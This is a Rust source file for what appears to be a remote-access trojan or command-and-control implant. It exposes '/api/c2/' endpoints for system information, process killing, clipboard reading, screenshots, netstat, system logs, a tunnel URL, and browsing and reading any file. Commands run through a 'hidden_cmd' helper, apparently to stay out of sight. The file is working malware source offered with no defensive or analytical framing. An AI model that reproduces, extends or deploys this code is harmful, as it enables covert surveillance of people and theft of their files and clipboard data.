//! System information + file browsing endpoints (Ring 1 only)
//!
//! All the logic ported from telegram_bot.rs into REST endpoints.

use actix_web::{get, delete, web, HttpRequest, HttpResponse};
use serde::Deserialize;
use sysinfo::{System, SystemExt, CpuExt, ProcessExt, PidExt};
use crate::utils::hidden_cmd::hidden_cmd;

// ── Sysinfo ──────────────────────────────────────────────────────────────────

/// GET /api/c2/sysinfo — Full system information
#[get("/api/c2/sysinfo")]
pub async fn sysinfo_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let mut sys = System::new_all();
    sys.refresh_all();

    let info = serde_json::json!({
        "os": {
            "name": sys.name().unwrap_or_default(),
            "version": sys.os_version().unwrap_or_default(),
            "kernel": sys.kernel_version().unwrap_or_default(),
            "hostname": sys.host_name().unwrap_or_default(),
        },
        "cpu": {
            "count": sys.cpus().len(),
            "brand": sys.cpus().first().map(|c| c.brand().to_string()).unwrap_or_default(),
            "usage_per_core": sys.cpus().iter().map(|c| c.cpu_usage()).collect::<Vec<f32>>(),
            "global_usage": sys.global_cpu_info().cpu_usage(),
        },
        "memory": {
            "total_mb": sys.total_memory() / 1024 / 1024,
            "used_mb": sys.used_memory() / 1024 / 1024,
            "free_mb": (sys.total_memory() - sys.used_memory()) / 1024 / 1024,
            "swap_total_mb": sys.total_swap() / 1024 / 1024,
            "swap_used_mb": sys.used_swap() / 1024 / 1024,
        },
        "uptime_secs": sys.uptime(),
    });

    HttpResponse::Ok()
        .append_header(("Access-Control-Allow-Origin", "*"))
        .json(info)
}

// ── Process List ─────────────────────────────────────────────────────────────

/// GET /api/c2/ps — Process list with PID, name, CPU%, memory
#[get("/api/c2/ps")]
pub async fn ps_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let mut sys = System::new_all();
    sys.refresh_all();

    let processes: Vec<serde_json::Value> = sys.processes().iter()
        .map(|(pid, proc)| serde_json::json!({
            "pid": pid.as_u32(),
            "name": proc.name(),
            "cpu": proc.cpu_usage(),
            "memory_mb": proc.memory() / 1024 / 1024,
            "cmd": proc.cmd().join(" "),
        }))
        .collect();

    HttpResponse::Ok()
        .append_header(("Access-Control-Allow-Origin", "*"))
        .json(processes)
}

// ── Kill Process ─────────────────────────────────────────────────────────────

/// DELETE /api/c2/kill/{pid} — Kill a process by PID
#[delete("/api/c2/kill/{pid}")]
pub async fn kill_handler(req: HttpRequest, path: web::Path<u32>) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let pid = path.into_inner();
    let output = if cfg!(target_os = "windows") {
        hidden_cmd("taskkill")
            .args(&["/PID", &pid.to_string(), "/F"])
            .output()
    } else {
        hidden_cmd("kill")
            .args(&["-9", &pid.to_string()])
            .output()
    };

    match output {
        Ok(out) => {
            let msg = String::from_utf8_lossy(&out.stdout).to_string()
                + &String::from_utf8_lossy(&out.stderr);
            HttpResponse::Ok()
                .append_header(("Access-Control-Allow-Origin", "*"))
                .body(msg)
        }
        Err(e) => HttpResponse::InternalServerError().body(format!("Kill failed: {}", e)),
    }
}

// ── Clipboard ────────────────────────────────────────────────────────────────

/// GET /api/c2/clipboard — Read clipboard content
#[get("/api/c2/clipboard")]
pub async fn clipboard_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let output = if cfg!(target_os = "windows") {
        hidden_cmd("powershell")
            .args(&["-Command", "Get-Clipboard"])
            .output()
    } else {
        hidden_cmd("sh")
            .args(&["-c", "xclip -selection clipboard -o 2>/dev/null || xsel --clipboard --output 2>/dev/null || echo 'No clipboard tool'"])
            .output()
    };

    match output {
        Ok(out) => HttpResponse::Ok()
            .append_header(("Access-Control-Allow-Origin", "*"))
            .body(String::from_utf8_lossy(&out.stdout).to_string()),
        Err(e) => HttpResponse::InternalServerError().body(format!("Clipboard read failed: {}", e)),
    }
}

// ── Screenshot ───────────────────────────────────────────────────────────────

/// GET /api/c2/screenshot — Take a screenshot, return PNG bytes
#[get("/api/c2/screenshot")]
pub async fn screenshot_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    #[cfg(target_os = "windows")]
    {
        use screenshots::Screen;

        let result = (|| -> Result<Vec<u8>, String> {
            let screens = Screen::all()
                .map_err(|e| format!("Failed to enumerate screens: {}", e))?;
            let screen = screens.first()
                .ok_or_else(|| "No screens found".to_string())?;
            let image = screen.capture()
                .map_err(|e| format!("Failed to capture screen: {}", e))?;

            let timestamp = std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap_or_default()
                .as_secs();
            let temp_path = std::env::temp_dir().join(format!("ztl_ss_{}.png", timestamp));

            image.save(&temp_path)
                .map_err(|e| format!("Failed to save screenshot: {}", e))?;
            let bytes = std::fs::read(&temp_path)
                .map_err(|e| format!("Failed to read screenshot file: {}", e))?;
            let _ = std::fs::remove_file(&temp_path);

            Ok(bytes)
        })();

        match result {
            Ok(png_bytes) => HttpResponse::Ok()
                .content_type("image/png")
                .append_header(("Access-Control-Allow-Origin", "*"))
                .body(png_bytes),
            Err(e) => HttpResponse::InternalServerError().body(e),
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        HttpResponse::InternalServerError().body("Screenshot only supported on Windows")
    }
}

// ── Netstat ──────────────────────────────────────────────────────────────────

/// GET /api/c2/netstat — Network connections
#[get("/api/c2/netstat")]
pub async fn netstat_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let output = if cfg!(target_os = "windows") {
        hidden_cmd("netstat").args(&["-an"]).output()
    } else {
        hidden_cmd("sh").args(&["-c", "ss -tunapl 2>/dev/null || netstat -tunapl"]).output()
    };

    match output {
        Ok(out) => HttpResponse::Ok()
            .append_header(("Access-Control-Allow-Origin", "*"))
            .body(String::from_utf8_lossy(&out.stdout).to_string()),
        Err(e) => HttpResponse::InternalServerError().body(format!("Netstat failed: {}", e)),
    }
}

// ── Logs ─────────────────────────────────────────────────────────────────────

/// GET /api/c2/logs — System logs (last 100 lines)
#[get("/api/c2/logs")]
pub async fn logs_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let output = if cfg!(target_os = "windows") {
        hidden_cmd("powershell")
            .args(&["-Command", "Get-EventLog -LogName System -Newest 100 | Format-Table -AutoSize | Out-String -Width 200"])
            .output()
    } else {
        hidden_cmd("sh")
            .args(&["-c", "journalctl -n 100 --no-pager 2>/dev/null || tail -100 /var/log/syslog"])
            .output()
    };

    match output {
        Ok(out) => HttpResponse::Ok()
            .append_header(("Access-Control-Allow-Origin", "*"))
            .body(String::from_utf8_lossy(&out.stdout).to_string()),
        Err(e) => HttpResponse::InternalServerError().body(format!("Logs failed: {}", e)),
    }
}

// ── Tunnel URL ───────────────────────────────────────────────────────────────

/// GET /api/c2/tunnel/url — Current tunnel URL
#[get("/api/c2/tunnel/url")]
pub async fn tunnel_url_handler(req: HttpRequest) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let url = crate::file_operations::file_control::get_tunnel_url().await;
    let url_str = if url.is_empty() { "No tunnel active".to_string() } else { url };
    HttpResponse::Ok()
        .append_header(("Access-Control-Allow-Origin", "*"))
        .body(url_str)
}

// ── File Browser ─────────────────────────────────────────────────────────────

#[derive(Deserialize)]
pub struct PathQuery {
    pub path: Option<String>,
}

/// GET /api/c2/files?path=/some/dir — List directory contents
#[get("/api/c2/files")]
pub async fn files_handler(req: HttpRequest, query: web::Query<PathQuery>) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let path_str = query.path.clone().unwrap_or_else(|| {
        if cfg!(target_os = "windows") { "C:\\".to_string() } else { "/".to_string() }
    });

    let path = std::path::Path::new(&path_str);
    if !path.exists() {
        return HttpResponse::NotFound().json(serde_json::json!({
            "error": "Path does not exist",
            "path": path_str
        }));
    }

    if path.is_file() {
        // Single file info
        let meta = std::fs::metadata(path).ok();
        return HttpResponse::Ok()
            .append_header(("Access-Control-Allow-Origin", "*"))
            .json(serde_json::json!({
                "type": "file",
                "path": path_str,
                "size": meta.as_ref().map(|m| m.len()).unwrap_or(0),
            }));
    }

    // Directory listing
    match std::fs::read_dir(path) {
        Ok(entries) => {
            let items: Vec<serde_json::Value> = entries
                .filter_map(|e| e.ok())
                .take(500) // Limit to prevent overload
                .map(|entry| {
                    let meta = entry.metadata().ok();
                    let is_dir = meta.as_ref().map(|m| m.is_dir()).unwrap_or(false);
                    serde_json::json!({
                        "name": entry.file_name().to_string_lossy(),
                        "is_dir": is_dir,
                        "size": if is_dir { 0 } else { meta.as_ref().map(|m| m.len()).unwrap_or(0) },
                        "path": entry.path().to_string_lossy(),
                    })
                })
                .collect();

            HttpResponse::Ok()
                .append_header(("Access-Control-Allow-Origin", "*"))
                .json(serde_json::json!({
                    "type": "directory",
                    "path": path_str,
                    "entries": items,
                }))
        }
        Err(e) => HttpResponse::InternalServerError().json(serde_json::json!({
            "error": format!("Cannot read directory: {}", e),
        })),
    }
}

/// GET /api/c2/files/read?path=/some/file — Read file content
#[get("/api/c2/files/read")]
pub async fn file_read_handler(req: HttpRequest, query: web::Query<PathQuery>) -> HttpResponse {
    if !super::auth::validate_c2_token(&req) {
        return HttpResponse::Unauthorized().finish();
    }

    let path_str = match &query.path {
        Some(p) => p.clone(),
        None => return HttpResponse::BadRequest().body("Missing 'path' parameter"),
    };

    let path = std::path::Path::new(&path_str);
    if !path.exists() || !path.is_file() {
        return HttpResponse::NotFound().body("File not found");
    }

    // Limit to 1MB to prevent memory issues
    let meta = std::fs::metadata(path).ok();
    if let Some(m) = &meta {
        if m.len() > 1_048_576 {
            return HttpResponse::PayloadTooLarge()
                .body(format!("File too large ({} bytes, max 1MB)", m.len()));
        }
    }

    match std::fs::read_to_string(path) {
        Ok(content) => HttpResponse::Ok()
            .append_header(("Access-Control-Allow-Origin", "*"))
            .content_type("text/plain; charset=utf-8")
            .body(content),
        Err(_) => {
            // Binary file — return as base64
            match std::fs::read(path) {
                Ok(bytes) => {
                    use base64::{engine::general_purpose::STANDARD, Engine as _};
                    let b64 = STANDARD.encode(&bytes);
                    HttpResponse::Ok()
                        .append_header(("Access-Control-Allow-Origin", "*"))
                        .content_type("application/base64")
                        .body(b64)
                }
                Err(e) => HttpResponse::InternalServerError()
                    .body(format!("Read failed: {}", e)),
            }
        }
    }
}
